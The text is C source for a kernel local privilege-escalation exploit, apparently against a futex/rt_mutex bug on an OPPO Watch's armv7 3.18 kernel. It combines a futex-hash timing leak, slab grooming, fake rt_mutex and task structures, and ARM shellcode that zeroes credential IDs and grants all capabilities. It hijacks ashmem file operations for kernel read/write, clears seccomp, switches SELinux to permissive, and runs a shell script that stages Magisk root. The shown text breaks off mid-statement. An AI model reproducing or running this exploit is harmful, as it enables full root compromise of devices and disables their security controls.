/*
 * gl32.c - armv7 GhostLock (CVE-2026-43499) exploit attempt for OPPO Watch
 * kernel 3.18.107-ga93fc93 (OW19W2).
 *
 * Architecture (ported from the KEYone 3.18 groomer, re-derived for this
 * kernel from ow19w3.elf):
 *   1. KernelSnitch futex-hash leak of a child's mm_struct:
 *        hash_futex = jhash2({addr & ~0xfff, mm}, initval = addr & 0xfff)
 *        hashsize   = roundup_pow2(256 * num_possible_cpus) = 1024
 *      (private futex keys do not require a mapped address).
 *   2. mm_struct slab geometry: object 0x1a8 -> stride 0x1c0 (64-byte
 *      HWCACHE_ALIGN), SLUB order 3 (0x8000), 73 objects per slab.
 *      Groom pre/leak/post children pinned via /proc/pid/mem fds, then free
 *      the target slab so the buddy gives the order-3 block to an AF_UNIX
 *      SOCK_STREAM 32 KB send (alloc_skb_with_frags, max_page_order=3).
 *   3. Trigger the stale-waiter chain via the owner thread's
 *      FUTEX_LOCK_PI(f_pi_chain) 400 ms timeout -> remove_waiter ->
 *      rt_mutex_adjust_prio_chain.  W is stack-overlaid by the waiter's
 *      setsockopt MCAST_JOIN_SOURCE_GROUP copy (delta 0x3c).
 *      Fake lock at base: wait_lock=0, leftmost=A, owner=O (fake task in
 *      the same page).  Chain dequeues W (empty wipe), enqueues W as root
 *      (leftmost=W), goes to owner O, then rt_mutex_dequeue_pi(O, A)
 *      rb_erases A->pi_tree_entry whose pc = target-4, so
 *      parent->rb_right (== target) is set to 0.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/resource.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <linux/futex.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* mm_struct slab geometry (armv7 3.18.107): 0x1a8 obj, 64B align -> 0x1c0
 * stride; empirically (3 KernelSnitch leaks) the slab is order-1 (0x2000)
 * with 18 objects per slab. */
#define MM_OBJS    18
#define MM_STRIDE  0x1c0u
#define MM_SLAB    0x2000u
#define PRE_N      (MM_OBJS - 1)
#define POST_N     MM_OBJS
#define SPRAY_SLABS 32
#define SKB_SIZE   8192
#define SKB_PAIRS  32

typedef uint32_t u32;
typedef uint64_t u64;
typedef uint8_t u8;

/* ------------------------------------------------------------------ */
/* logging                                                            */
/* ------------------------------------------------------------------ */
static int g_logfd = -1;
static void gl_log(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n > 0) {
        if (g_logfd >= 0) { write(g_logfd, buf, (size_t)n); fsync(g_logfd); }
        write(1, buf, (size_t)n);
    }
}
static int g_log_open(const char *path) {
    g_logfd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0600);
    return g_logfd;
}

/* ------------------------------------------------------------------ */
/* KernelSnitch (armv7 3.18)                                           */
/* ------------------------------------------------------------------ */
static inline u32 rol32(u32 w, unsigned s) { return (w << (s & 31)) | (w >> ((-s) & 31)); }

static inline u32 jhash2_2(u32 w0, u32 w1, u32 initval) {
    u32 a, b, c;
    a = b = c = 0xdeadbeefu + (2u << 2) + initval;
    a += w0;
    b += w1;
    c ^= b; c -= rol32(b, 14);
    a ^= c; a -= rol32(c, 11);
    b ^= a; b -= rol32(a, 25);
    c ^= b; c -= rol32(b, 16);
    a ^= c; a -= rol32(c, 4);
    b ^= a; b -= rol32(a, 14);
    c ^= b; c -= rol32(b, 24);
    return c;
}
#define HASH_MASK 0x3ffu
static inline u32 fhash(u32 addr, u32 mm) {
    return jhash2_2(addr & ~0xfffu, mm, addr & 0xfffu) & HASH_MASK;
}

static inline int futex_wake_priv(u32 *u) {
    return (int)syscall(__NR_futex, u, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
}
static inline uint64_t now_ns(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000000000ull + (uint64_t)t.tv_nsec;
}

#define KS_PILE 512
static volatile u32 ks_pile_word;
static void *ks_piler(void *a) {
    (void)a;
    syscall(__NR_futex, (u32 *)&ks_pile_word, FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0);
    return NULL;
}

#define KS_REP 128
#define KS_LOWAVG 8
static int ks_cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}
static uint64_t ks_measure(u32 addr) {
    uint64_t v[KS_REP];
    for (int i = 0; i < KS_REP; i++) {
        sched_yield();
        uint64_t t0 = now_ns();
        futex_wake_priv((u32 *)(uintptr_t)addr);
        uint64_t t1 = now_ns();
        v[i] = t1 - t0;
    }
    qsort(v, KS_REP, sizeof(v[0]), ks_cmp_u64);
    uint64_t s = 0;
    for (int i = 0; i < KS_LOWAVG; i++) s += v[i];
    return s / KS_LOWAVG;
}

struct ks_shared {
    volatile int done;          /* child finished collision search */
    volatile int nf;
    volatile u32 addrs[8];
};

/* runs in the leak child (whose mm is the leak target) */
static void ks_find_collisions(struct ks_shared *st) {
    pthread_t tid[KS_PILE];
    pthread_attr_t at;
    pthread_attr_init(&at);
    pthread_attr_setstacksize(&at, 64 * 1024);
    int made = 0;
    for (int i = 0; i < KS_PILE; i++) {
        if (pthread_create(&tid[i], &at, ks_piler, NULL) != 0) break;
        made++;
    }
    gl_log("[child] pile threads made=%d\n", made);
    usleep(300000);

    uint64_t b1 = ks_measure(0x21000000u);
    uint64_t b2 = ks_measure(0x22000000u);
    uint64_t approx = b1 < b2 ? b1 : b2;
    gl_log("[child] approx=%llu ns\n", (unsigned long long)approx);

    u32 starts[2] = { 0x20000000u, 0x30000000u };
    int nf = 0;
    for (int si = 0; si < 2 && nf < 4; si++) {
        for (u32 i = 2; i < 30000 && nf < 4; i++) {
            u32 addr = starts[si] + i * 0x1000u + ((i * 8u) & 0xfffu);
            uint64_t t = ks_measure(addr);
            if (t > approx * 5) {
                st->addrs[nf++] = addr;
                gl_log("[child] collision %d: addr=%08x t=%llu\n", nf, addr,
                       (unsigned long long)t);
            }
        }
    }
    st->nf = nf;
    st->done = 1;
}

/* runs in the parent: brute force candidate mm over all 64-aligned addrs */
static int ks_brute_mm(struct ks_shared *st, u32 *out_mm) {
    int nf = st->nf;
    if (nf < 2) return 0;
    u32 found[16];
    int n = 0;
    for (u64 c = 0x80000000ull; c < 0x100000000ull; c += 0x40) {
        u32 cand = (u32)c;
        u32 h0 = fhash(st->addrs[0], cand);
        int ok = 1;
        for (int k = 1; k < nf; k++) {
            if (fhash(st->addrs[k], cand) != h0) { ok = 0; break; }
        }
        if (ok) {
            if (n < 16) found[n] = cand;
            n++;
        }
    }
    if (n == 0) return 0;
    gl_log("[parent] mm candidates=%d first=%08x\n", n, found[0]);
    for (int i = 0; i < n && i < 16; i++) gl_log("   cand[%d]=%08x\n", i, found[i]);
    /* prefer candidate aligned on the expected 0x1c0 object grid */
    for (int i = 0; i < n && i < 16; i++) {
        u32 c = found[i];
        if ((c % MM_STRIDE) == 0 || ((c & (MM_SLAB - 1)) % MM_STRIDE) == 0) {
            *out_mm = c;
            gl_log("[parent] picked %08x (mod1c0=%u)\n", c, c % MM_STRIDE);
            return 1;
        }
    }
    *out_mm = found[0];
    gl_log("[parent] picked fallback %08x\n", found[0]);
    return 1;
}

/* ------------------------------------------------------------------ */
/* helpers                                                            */
/* ------------------------------------------------------------------ */
static void pin_cpu(int cpu) {
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

static pid_t fork_pause(void) {
    pid_t c = fork();
    if (c == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL);
        if (getppid() == 1) _exit(0);
        pause();
        _exit(0);
    }
    return c;
}
static int pin_mm(pid_t pid) {
    char p[64];
    snprintf(p, sizeof(p), "/proc/%d/mem", (int)pid);
    return open(p, O_RDONLY);
}
static void kill_wait(pid_t p) {
    if (p > 0) { kill(p, SIGKILL); waitpid(p, NULL, 0); }
}

/* ------------------------------------------------------------------ */
/* fake page payload & trigger globals                                */
/* ------------------------------------------------------------------ */
#define FAKE_A_OFF 0x100u
#define FAKE_O_OFF 0x1000u
#ifndef TARGET_SELINUX
#define TARGET_SELINUX 0xc10fa4c4u
#endif
#ifndef TARGET_PANIC_OOPS
#define TARGET_PANIC_OOPS 0xc10bd4c0u
#endif

static u32 g_base = 0;
static int g_probe_tree = 0, g_probe_owner = 0, g_probe_lock = 0, g_alt = 0, g_cap = 0;
static int g_sc_sel = 0, g_spin = 0; /* 0=restore+allow, 1=full, 2=restore+deny */
static int g_idle = 0;
#define CAP_SLOT 0xc0fbfad4u
#define SC_OFF 0x1600u
/* v3: restore capable slot to selinux_capable, return 0, touch nothing else */
static const u32 g_sc_restore[] = {
    0xe59f200c, /* ldr  r2, [pc, #12] -> &CAP_SLOT */
    0xe59f300c, /* ldr  r3, [pc, #12] -> orig selinux_capable */
    0xe5823000, /* str  r3, [r2] */
    0xe3a00000, /* mov  r0, #0 */
    0xe12fff1e, /* bx   lr */
    0xc0fbfad4,
    0xc021c354,
};

/* v4: restore capable slot, return 1 (deny) - control for the "capable->true" hang */
static const u32 g_sc_deny[] = {
    0xe59f200c, /* ldr  r2, [pc, #12] -> &CAP_SLOT */
    0xe59f300c, /* ldr  r3, [pc, #12] -> orig selinux_capable */
    0xe5823000, /* str  r3, [r2] */
    0xe3a00001, /* mov  r0, #1 */
    0xe12fff1e, /* bx   lr */
    0xc0fbfad4,
    0xc021c354,
};

/* v2: restore slot, printk("PWNSC\n") marker, kptr_restrict=0, cred uids=0 + all caps */
static const u32 g_sc_full[] = {
    0xe92d4001, /* push {r0, lr} */
    0xe59f2070, /* ldr  r2, [pc, #112] -> &CAP_SLOT */
    0xe59f3070, /* ldr  r3, [pc, #112] -> orig selinux_capable */
    0xe5823000, /* str  r3, [r2]       restore slot */
    0xe28f005c, /* add  r0, pc, #92    -> msg */
    0xe59f3068, /* ldr  r3, [pc, #104] -> printk */
    0xe12fff33, /* blx  r3             printk("PWNSC\n") */
    0xe59f2064, /* ldr  r2, [pc, #100] -> &kptr_restrict */
    0xe3a03000, /* mov  r3, #0 */
    0xe5823000, /* str  r3, [r2]       kptr_restrict = 0 marker */
    0xe59d0000, /* ldr  r0, [sp]       cred back */
    0xe3a01000, /* mov  r1, #0 */
    0xe5801004, /* str  r1, [r0, #4]   uid   */
    0xe5801008, /* str  r1, [r0, #8]   gid   */
    0xe580100c, /* str  r1, [r0, #12]  suid  */
    0xe5801010, /* str  r1, [r0, #16]  sgid  */
    0xe5801014, /* str  r1, [r0, #20]  euid  */
    0xe5801018, /* str  r1, [r0, #24]  egid  */
    0xe580101c, /* str  r1, [r0, #28]  fsuid */
    0xe5801020, /* str  r1, [r0, #32]  fsgid */
    0xe3e01000, /* mvn  r1, #0 */
    0xe5801030, /* str  r1, [r0, #48]  cap_permitted lo */
    0xe5801034, /* str  r1, [r0, #52]  cap_permitted hi */
    0xe5801038, /* str  r1, [r0, #56]  cap_effective lo */
    0xe580103c, /* str  r1, [r0, #60]  cap_effective hi */
    0xe3a00000, /* mov  r0, #0 */
    0xe59de004, /* ldr  lr, [sp, #4] */
    0xe28dd008, /* add  sp, sp, #8 */
    0xe12fff1e, /* bx   lr */
    0x534e5750, /* "PWNSC\n\0" */
    0x00000a43,
    0xc0fbfad4, /* slot address */
    0xc021c354, /* orig selinux_capable */
    0xc09f5478, /* printk */
    0xc0fa01d0, /* kptr_restrict address */
};

/* ---- KRW via ashmem_misc.fops hijack ---- */
#define ASHMEM_MISC_ADDR 0xc1012f4cu
#define ASHMEM_MISC_FOPS (ASHMEM_MISC_ADDR + 8u)
#define ASHMEM_FOPS_ADDR 0xc0a8a834u
#define ASHMEM_IOCTL_ADDR 0xc0695fe0u
#define CONFIGFS_READ_FILE_ADDR 0xc01938ccu
#define CONFIGFS_WRITE_FILE_ADDR 0xc019376cu
#define MISC_LIST_ADDR 0xc0fe21f4u
#define INIT_TASK_ADDR 0xc0fa8930u
#define K_TASKS_OFF 0x208u
#define K_COMM_OFF 0x3a0u
#define K_CRED_OFF 0x39cu
#define ASHMEM_SET_NAME 0x41007701u
#define KRW_STUB_OPEN_OFF 0x1650u
#define KRW_STUB_RET0_OFF 0x1670u
#define KRW_AUX_OFF 0x1680u

static int g_krw = 0;
static const char *g_magisk_src = NULL;
static int g_z = 0;
static u32 g_zarg = 0;
static int g_ff = 0;
static u32 g_ff_target = 0;
static int g_krw_fd = -1;
static u32 g_krw_base = 0;
static u8 g_krw_img[0x40];

/* open stub: r0=inode, r1=file -> file->private_data = &ashmem_misc; return 0 */
static const u32 g_krw_stub_open[] = {
    0xe59f2008, /* ldr r2, [pc, #8] -> 0xc1012f4c */
    0xe5812094, /* str r2, [r1, #0x94] */
    0xe3a00000, /* mov r0, #0 */
    0xe12fff1e, /* bx lr */
    0xc1012f4c,
};

static void krw_img_set(u32 page)
{
    memset(g_krw_img, 0, sizeof(g_krw_img));
    *(u32 *)(g_krw_img + 0x10) = page; /* configfs_buffer.page */
    *(u32 *)(g_krw_img + 0x18) = 1;    /* mutex.count = 1 (unlocked) */
}

static void krw_blob_commit(void)
{
    char name[256];
    int i, j;
    memset(name, 0x41, sizeof(name));
    for (i = 0; i < 0x35; i++)
        name[i] = g_krw_img[0x0b + i] ? (char)g_krw_img[0x0b + i] : 1;
    name[0x35] = 0;
    ioctl(g_krw_fd, ASHMEM_SET_NAME, name);
    for (i = 0x35; i >= 1; i--) {
        if (g_krw_img[0x0b + i - 1] == 0) {
            memset(name, 0x41, sizeof(name));
            for (j = 0; j < i - 1; j++)
                name[j] = g_krw_img[0x0b + j] ? (char)g_krw_img[0x0b + j] : 1;
            name[i - 1] = 0;
            ioctl(g_krw_fd, ASHMEM_SET_NAME, name);
        }
    }
}

static int krw_read(u32 addr, void *buf, u32 len)
{
    u8 *o = (u8 *)buf;
    u32 done = 0;
    while (done < len) {
        u32 chunk = len - done;
        if (chunk > 0xff) chunk = 0xff;
        krw_img_set(addr + done);
        krw_blob_commit();
        errno = 0;
        ssize_t n = pread(g_krw_fd, o + done, chunk, 0);
        if (n <= 0) {
            gl_log("[K] pread fail addr=%08x n=%zd errno=%d\n", addr + done, n, errno);
            return -1;
        }
        done += (u32)n;
    }
    return 0;
}

/* copy_from_user into configfs_buffer.page: the buffer ends right at a PROT_NONE
   page, so the copy faults on the last byte. The fault fixup zeroes the rest and
   returns a non-zero remainder, which makes configfs_write_file bail with -EFAULT
   before the ops->store call (that path dereferences the non-configfs dentry). */
static int krw_write(u32 addr, const void *buf, u32 len)
{
    u8 *p;
    ssize_t r;
    int e;
    if (len == 0 || len >= 0x1000) return -1;
    p = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) return -1;
    if (mprotect(p + 0x1000, 0x1000, PROT_NONE) != 0) { munmap(p, 0x2000); return -1; }
    memcpy(p + 0x1000 - len, buf, len);
    krw_img_set(addr);
    krw_blob_commit();
    errno = 0;
    r = write(g_krw_fd, p + 0x1000 - len, len + 1);
    e = errno;
    gl_log("[K] write %08x len=%u ret=%zd errno=%d\n", addr, len, r, e);
    munmap(p, 0x2000);
    return (r < 0 && e == EFAULT) ? 0 : -1;
}

static void do_magisk_stage(const char *src)
{
    char cmd[4096];
    pid_t p;
    int st = 0;
    if (!src || !*src) { gl_log("[M] no magisk src\n"); return; }
    snprintf(cmd, sizeof(cmd),
        "umask 022; "
        "rm -rf /data/local/tmp/magisk-adb; mkdir -p /data/local/tmp/magisk-adb; "
        "cp -a '%s'/. /data/local/tmp/magisk-adb/; chmod -R 755 /data/local/tmp/magisk-adb; "
        "cd /data/local/tmp/magisk-adb || exit 1; "
        "export PATH=/system/bin:/system/xbin:/sbin; "
        "./busybox nsenter -t 1 -m -- /system/bin/sh /data/local/tmp/magisk-adb/magisk-adb.sh up "
        "> /data/local/tmp/magisk-up.log 2>&1; "
        "U1=$(grep '^org.lsposed.lsprivilege ' /data/system/packages.list | cut -d' ' -f2); "
        "U2=$(grep '^com.topjohnwu.magisk ' /data/system/packages.list | cut -d' ' -f2); "
        "/data/local/tmp/magisk-adb/magisk-adb.sh grant ${U1:-10113} ${U2:-10114} "
        ">> /data/local/tmp/magisk-up.log 2>&1; "
        "chmod 644 /data/local/tmp/magisk-up.log; "
        "echo __MAGISK_DONE__ >> /data/local/tmp/magisk-up.log",
        src);
    gl_log("[M] magisk stage start\n");
    p = fork();
    if (p == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    if (p > 0) {
        waitpid(p, &st, 0);
        gl_log("[M] magisk stage rc=%d\n", st);
    }
}

static int do_krw(u32 base)
{
    g_krw_base = base;
    gl_log("[K] krw enter base=%08x value=%08x\n", base, base + SC_OFF);
    errno = 0;
    int fd = open("/dev/ashmem", O_RDWR);
    g_krw_fd = fd;
    gl_log("[K] open ashmem fd=%d errno=%d\n", fd, errno);
    if (fd < 0) return 0;

    u32 v = 0;
    if (krw_read(ASHMEM_MISC_ADDR + 8, &v, 4)) return 0;
    gl_log("[K] [ashmem_misc+8]=%08x expect=%08x\n", v, base + SC_OFF);

    u32 t = 0;
    if (krw_read(INIT_TASK_ADDR + K_TASKS_OFF, &t, 4)) return 0;
    gl_log("[K] init_task.tasks.next=%08x\n", t);

    char selfc[20];
    memset(selfc, 0, sizeof(selfc));
    {
        int sf = open("/proc/self/comm", O_RDONLY);
        if (sf >= 0) { ssize_t sn = read(sf, selfc, 15); (void)sn; close(sf); }
        for (char *p = selfc; *p; p++) if (*p == '\n') *p = 0;
    }
    gl_log("[K] self comm=%s\n", selfc);

    u32 node = t, task = 0;
    u32 creds[16];
    u32 tasks[16];
    int ncreds = 0;
    for (int i = 0; i < 600; i++) {
        if (node == INIT_TASK_ADDR + K_TASKS_OFF) break;
        task = node - K_TASKS_OFF;
        char comm[20];
        memset(comm, 0, sizeof(comm));
        if (krw_read(task + K_COMM_OFF, comm, 16)) return 0;
        if (!strcmp(comm, selfc)) {
            u32 c = 0, rc = 0;
            if (krw_read(task + K_CRED_OFF, &c, 4)) return 0;
            if (krw_read(task + K_CRED_OFF - 4, &rc, 4)) return 0;
            gl_log("[K] match[%d] task=%08x cred=%08x real=%08x\n", ncreds, task, c, rc);
            if (ncreds < 16) { tasks[ncreds] = task; creds[ncreds++] = c; }
        }
        if (krw_read(task + K_TASKS_OFF, &node, 4)) return 0;
    }
    if (!ncreds) { gl_log("[K] task not found\n"); return 0; }
    gl_log("[K] pid=%d tid=%d matches=%d\n", (int)getpid(), (int)syscall(__NR_gettid), ncreds);
    {
        int cf = open("/data/data/com.termux/files/home/cred.txt",
                      O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (cf >= 0) {
            char b[120];
            int n = snprintf(b, sizeof(b), "n=%d cred0=%08x\n", ncreds, creds[0]);
            write(cf, b, (unsigned)n);
            close(cf);
            gl_log("[K] cred.txt written\n");
        }
    }
    {
        u8 zz[0x20];
        u8 ff[0x20];
        memset(zz, 0, sizeof(zz));
        memset(ff, 0xff, sizeof(ff));
        for (int k = 0; k < ncreds; k++) {
            u32 before = 0, back[8];
            krw_read(creds[k] + 4, &before, 4);
            gl_log("[K] cred[%d]=%08x uid_before=%u\n", k, creds[k], before);
            krw_write(creds[k] + 4, zz, sizeof(zz));
            krw_write(creds[k] + 0x28, ff, sizeof(ff));
            memset(back, 0xff, sizeof(back));
            if (krw_read(creds[k] + 4, back, sizeof(back)) == 0)
                gl_log("[K] ids=%08x %08x %08x %08x %08x %08x %08x %08x\n",
                       back[0], back[1], back[2], back[3], back[4], back[5], back[6], back[7]);
            gl_log("[K] uid=%d euid=%d\n", getuid(), geteuid());
            if (getuid() == 0) break;
        }
    }
    if (getuid() != 0) return 0;
    /* seccomp: TIF_SECCOMP (0x800) is in thread_info->flags at the stack base
       (task->stack at +4); seccomp.mode is at +0x4a4. Clear the flag first (else the
       next syscall enters seccomp_phase1 with mode 0 -> BUG), then zero the mode.
       Write 8 bytes at the stack base so the collateral byte lands on addr_limit
       (0xbf000000, low byte already 0) instead of preempt_count. */
    {
        u32 z4 = 0;
        for (int k = 0; k < ncreds; k++) {
            u32 stk = 0, fl = 0, pc = 0;
            u8 w8[8];
            krw_read(tasks[k] + 4, &stk, 4);
            if (stk) {
                krw_read(stk, &fl, 4);
                krw_read(stk + 4, &pc, 4);
                *(u32 *)w8 = fl & ~0x800u;
                *(u32 *)(w8 + 4) = pc;
                krw_write(stk, w8, 8);
            }
            krw_write(tasks[k] + 0x4a4, &z4, 4);
            gl_log("[K] task[%d]=%08x stack=%08x flags=%08x->%08x\n",
                   k, tasks[k], stk, fl, fl & ~0x800u);
        }
    }
    {
        int sf = open("/proc/self/status", O_RDONLY);
        if (sf >= 0) {
            char sb[2048];
            int sn = read(sf, sb, sizeof(sb) - 1);
            close(sf);
            if (sn > 0) {
                sb[sn] = 0;
                char *q = strstr(sb, "Seccomp:");
                if (q) gl_log("[K] %.16s\n", q);
                q = strstr(sb, "CapEff:");
                if (q) gl_log("[K] %.20s\n", q);
            }
        }
    }
    /* one-shot state for the bring-up: SELinux permissive + oops-tolerant */
    {
        u32 z = 0, v = 0xffffffffu;
        krw_write(TARGET_SELINUX, &z, 4);
        krw_write(TARGET_PANIC_OOPS, &z, 4);
        krw_read(TARGET_SELINUX, &v, 4);
        gl_log("[K] selinux_enforcing=%u\n", v);
        krw_read(TARGET_PANIC_OOPS, &v, 4);
        gl_log("[K] panic_on_oops=%u\n", v);
    }
    {
        int f = open("/data/local/tmp/root_proof.txt",
                     O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (f >= 0) {
            const char *m = "ROOT uid=0 (krw write)\n";
            write(f, m, (unsigned)strlen(m));
            close(f);
            gl_log("[K] proof written\n");
        } else {
            gl_log("[K] proof open fail errno=%d\n", errno);
        }
    }
    /* safe restore：不能只写 4 字节。
       configfs 的 fill_write_buffer() 在 copy_from_user 之后还会执行
       buffer->page[count] = 0（count = len+1）。只写 4 字节时这个 0 落在
       0xc1012f59 = ashmem_misc.list.next 的 byte1，misc_list 被弄坏 →
       下一个 open("/dev/binder") 在 misc_open 遍历时 oops，misc_mtx 永不释放
       → zygote "Timed out waiting for threads to suspend" → 系统死。
       这里把 list.next/list.prev 和 fops 一起原样写回（12 字节，count=13，
       collateral 落在 0xc1012f61，位于本来就为 0 的 parent 字段里，无副作用）。 */
    {
        u32 img[3];
        img[0] = ASHMEM_FOPS_ADDR;
        if (krw_read(ASHMEM_MISC_FOPS + 4, &img[1], 8) == 0 &&
            krw_write(ASHMEM_MISC_FOPS, img, 12) == 0) {
            u32 back = 0;
            krw_read(ASHMEM_MISC_FOPS, &back, 4);
            gl_log("[K] ashmem_misc.fops restored safely to %08x (list=%08x/%08x)\n",
                   back, img[1], img[2]);
            if (back == ASHMEM_FOPS_ADDR && g_krw_fd >= 0) {
                close(g_krw_fd);
                g_krw_fd = -1;
            }
        } else {
            gl_log("[K] safe restore failed; keeping fake fops\n");
        }
    }
    do_magisk_stage(g_magisk_src);
    return 1;
}

static void make_fake_page(u8 *pg, u32 base, u32 target) {
    memset(pg, 0, SKB_SIZE);
    /* fake rt_mutex L at base+0 */
    u32 A = base + FAKE_A_OFF;
    u32 O = base + FAKE_O_OFF;
    *(u32 *)(pg + 0x000) = 0;       /* wait_lock (ticket, unlocked) */
    *(u32 *)(pg + 0x004) = 0;       /* waiters.rb_node */
    *(u32 *)(pg + 0x008) = A;       /* waiters_leftmost */
    if (g_probe_owner)
        *(u32 *)(pg + 0x00c) = 0xdead0000u;
    else if (g_alt)
        *(u32 *)(pg + 0x00c) = base + 0x800; /* alt fake owner */
    else
        *(u32 *)(pg + 0x00c) = O;       /* owner */
    /* fake top waiter A (rt_mutex_waiter) */
    *(u32 *)(pg + FAKE_A_OFF + 0x00) = 1;          /* tree.pc */
    *(u32 *)(pg + FAKE_A_OFF + 0x04) = 0;
    *(u32 *)(pg + FAKE_A_OFF + 0x08) = 0;
    *(u32 *)(pg + FAKE_A_OFF + 0x0c) = target - 4; /* pi_tree.pc (parent) */
    *(u32 *)(pg + FAKE_A_OFF + 0x10) = 0;          /* pi_tree.right */
    *(u32 *)(pg + FAKE_A_OFF + 0x14) = 0;          /* pi_tree.left */
    *(u32 *)(pg + FAKE_A_OFF + 0x18) = 0;          /* task */
    *(u32 *)(pg + FAKE_A_OFF + 0x1c) = base;       /* lock */
    *(u32 *)(pg + FAKE_A_OFF + 0x20) = 200;        /* prio */
    /* fake owner task_struct O */
    *(u32 *)(pg + FAKE_O_OFF + 0x008) = 2;    /* usage */
    *(u32 *)(pg + FAKE_O_OFF + 0x030) = 110;  /* prio */
    *(u32 *)(pg + FAKE_O_OFF + 0x038) = 110;  /* normal_prio */
    /* pi_lock(+0x4b8), pi_waiters(+0x4bc), leftmost(+0x4c0), blocked(+0x4c4)=0 */
    if (g_alt) {
        u32 O2 = base + 0x800;
        *(u32 *)(pg + 0x800 + 0x008) = 2;
        *(u32 *)(pg + 0x800 + 0x030) = 110;
        *(u32 *)(pg + 0x800 + 0x038) = 110;
        (void)O2;
    }
    if (g_krw) {
        /* [ASHMEM_MISC_FOPS] = base+SC_OFF (fake file_operations), collateral [VALUE+4]=ASHMEM_MISC_FOPS */
        u32 V = base + SC_OFF;
        *(u32 *)(pg + FAKE_A_OFF + 0x0c) = V;
        *(u32 *)(pg + FAKE_A_OFF + 0x10) = 0;
        *(u32 *)(pg + FAKE_A_OFF + 0x14) = ASHMEM_MISC_FOPS;
        u32 *fo = (u32 *)(pg + SC_OFF);
        /* everything from the original ashmem_fops except read/write, so other
           processes' ashmem ioctl/mmap/open/release keep working after the hijack */
        fo[0x04 / 4] = 0xc0695e34u; /* ashmem_llseek */
        fo[0x08 / 4] = CONFIGFS_READ_FILE_ADDR;
        fo[0x0c / 4] = CONFIGFS_WRITE_FILE_ADDR;
        fo[0x28 / 4] = ASHMEM_IOCTL_ADDR;
        fo[0x30 / 4] = 0xc0695b58u; /* ashmem_mmap */
        fo[0x34 / 4] = 0xc0695ad8u; /* ashmem_open: file->private_data = fresh asma */
        fo[0x3c / 4] = 0xc0695998u; /* ashmem_release */
    } else if (g_ff) {
        /* value write: [g_ff_target] = 0xffffffff (then parent=0xfffffffc deref oopses; write done) */
        *(u32 *)(pg + FAKE_A_OFF + 0x0c) = 0xffffffffu;
        *(u32 *)(pg + FAKE_A_OFF + 0x10) = 0;
        *(u32 *)(pg + FAKE_A_OFF + 0x14) = g_ff_target;
    } else if (g_cap) {
        /* write-what-where: [CAP_SLOT] = base+SC_OFF, collateral [base+SC_OFF+4]=CAP_SLOT */
        u32 V = base + SC_OFF;
        *(u32 *)(pg + FAKE_A_OFF + 0x0c) = V;              /* pi_tree.pc = value */
        *(u32 *)(pg + FAKE_A_OFF + 0x10) = 0;              /* right = 0 */
        *(u32 *)(pg + FAKE_A_OFF + 0x14) = CAP_SLOT;       /* left = target */
        u32 *sc = (u32 *)(pg + SC_OFF);
        int n = 0;
        sc[n++] = 0xea000000; /* b +8: skip clobbered word at +4 */
        sc[n++] = 0;
        {
            const u32 *src = g_sc_sel == 1 ? g_sc_full : g_sc_sel == 2 ? g_sc_deny : g_sc_restore;
            unsigned srcn = g_sc_sel == 1 ? (unsigned)(sizeof(g_sc_full) / sizeof(g_sc_full[0]))
                          : g_sc_sel == 2 ? (unsigned)(sizeof(g_sc_deny) / sizeof(g_sc_deny[0]))
                          : (unsigned)(sizeof(g_sc_restore) / sizeof(g_sc_restore[0]));
            for (unsigned i = 0; i < srcn; i++)
                sc[n + (int)i] = src[i];
        }
    }
}

/* trigger state */
static volatile u32 f_wait, f_pi_target, f_pi_chain;
static volatile int waiter_ready, owner_started, waiter_waiting;
static volatile int overlay_done;
static volatile int32_t waiter_tid = -1, owner_tid = -1;
static volatile int32_t waiter_ret = -999, waiter_errno = -1;
static volatile int32_t requeue_ret = -999, requeue_errno = -1;
static volatile int32_t overlay_ret = -999, overlay_errno = -1;
static volatile int32_t owner_futex_ret = -999, owner_futex_errno = -1;
static volatile int owner_done = 0;
static volatile int stop_spin = 0;
static uint8_t greqs[260] __attribute__((aligned(8)));
static int tcp_fd = -1;
static int g_wait_ms = 100;
static int cpu_waiter = 2, cpu_owner = 3;
#ifndef GPRIO
#define GPRIO 130
#endif
static u32 g_prio = GPRIO;

static long futex6(uint32_t *u, int op, uint32_t val, void *to, uint32_t *u2, uint32_t v3) {
    return syscall(__NR_futex, u, op, val, to, u2, v3);
}

static void *waiter_thread(void *arg) {
    (void)arg;
    pin_cpu(cpu_waiter);
    waiter_tid = (int32_t)syscall(__NR_gettid);
    futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    waiter_ready = 1;
    while (!owner_started) { }
    waiter_waiting = 1;
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_nsec += g_wait_ms * 1000000L;
    while (ts.tv_nsec >= 1000000000L) { ts.tv_nsec -= 1000000000L; ts.tv_sec += 1; }
    long r2 = futex6(&f_wait, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &ts, &f_pi_target, 0);
    waiter_errno = errno;
    waiter_ret = (int32_t)r2;
    errno = 0;
    long or = syscall(__NR_setsockopt, tcp_fd, IPPROTO_IP,
